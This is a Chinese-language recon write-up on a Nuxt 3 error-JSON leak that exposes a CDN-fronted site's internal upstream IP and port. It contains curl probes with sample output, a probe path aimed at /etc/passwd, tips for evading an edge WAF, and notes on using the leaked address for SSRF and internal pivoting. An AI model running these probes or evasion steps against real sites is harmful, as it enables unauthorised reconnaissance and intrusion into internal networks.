# Nuxt 3 /_payload.json 错误 JSON 泄露内网上游地址

## 结论
Nuxt(Nitro) 服务端对不存在路径的错误响应里，`url` 字段填的是服务端自认的请求 URL。
站点部署在 CDN/反代之后、由内网主机以非标端口承接上游时，该字段直接暴露
RFC1918 内网 IP + 真实监听端口。单请求、零凭据即可定性。

## 复现

### 1) 定性请求
```bash
T=https://<TARGET_HOST>
curl -sk --noproxy '*' -i -A "$ARTEX_UA" "$T/_payload.json"
```

实测响应（2026-11-09）：
```
HTTP/1.1 404 Not Found
Content-Type: application/json
Server: cloudflare
Cf-Cache-Status: DYNAMIC

{"error":true,"url":"https://10.20.8.30:51000/_payload.json","statusCode":404,
 "statusMessage":"Page not found: /_payload.json",
 "message":"Page not found: /_payload.json",
 "data":{"path":"/_payload.json"}}
```
共 237 字节。`Server: cloudflare` + `Cf-Cache-Status: DYNAMIC` 说明 CDN 未缓存、仅透传源站体。

### 2) 判据
- HTTP 404 + `Content-Type: application/json`
- body 约 200–400B，含 `"error":true` 与 `"url":"https://<ip>:<port>/_payload.json"`
- `url` 主机为 RFC1918 或内网域名，端口常为 5 位非标端口

满足即：泄露的是源站真实上游地址，不只是反射请求 Host。

### 3) 对照实验（必须做，否则容易把 CDN 错误页当泄露）
```bash
for p in "/" "/@vite/client" "/_nuxt/@fs/etc/passwd" "/__nuxt_vite_node__/" "/_payload.json?x=1"; do
  printf '%-32s ' "$p"
  curl -sk --noproxy '*' -o /tmp/o -w '%{http_code} %{content_type} %{size_download}\n' "$T$p"
  head -c 120 /tmp/o; echo
done
```
预期：全部返回 `text/html` 的 Nuxt 兜底页（约 3.2–3.3KB），**不含**上述 JSON 结构。
带 query 的 `/_payload.json?x=1` 也回兜底 → 证明泄露仅发生在该精确路径的 Nuxt 错误 JSON 分支，
不是统一拦截层、不是伪造响应。

### 4) 稳定性复核
同一请求连发两次，响应体 sha1 完全一致（排除随机/注入伪造）。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 返回 CDN 自建错误页 / 无 url 字段 | CDN 用自定义错误页替换了源站体；可换子域或 vhost 再试 |
| 返回纯 HTML 404 | 目标非 Nuxt，或错误处理已改为不序列化 url |
| 拿到代理欢迎页 / 假 200 | 本机 fake-ip 或企业代理；必须 `--noproxy '*'` / `trust_env=False` |
| 403 | 边缘 WAF；换 UA、改 HTTP/1.1、降速重试 |

## 后续利用
- 泄露的 `<内网IP>:<端口>` 是 SSRF、内网 pivot、后端直连的精确目标；非标端口本身就是绕开「只探 80/443」假设的情报。
- 公网直连该内网地址通常不可达，需要先获得 SSRF 或内网立足点。

## 适用范围与限制
- 严重度低：仅泄露地址/端口，无直接数据读取。
- 只对「Nuxt 错误分支可达 + CDN 透传源站体」的组合成立，两个条件任一不满足即无效。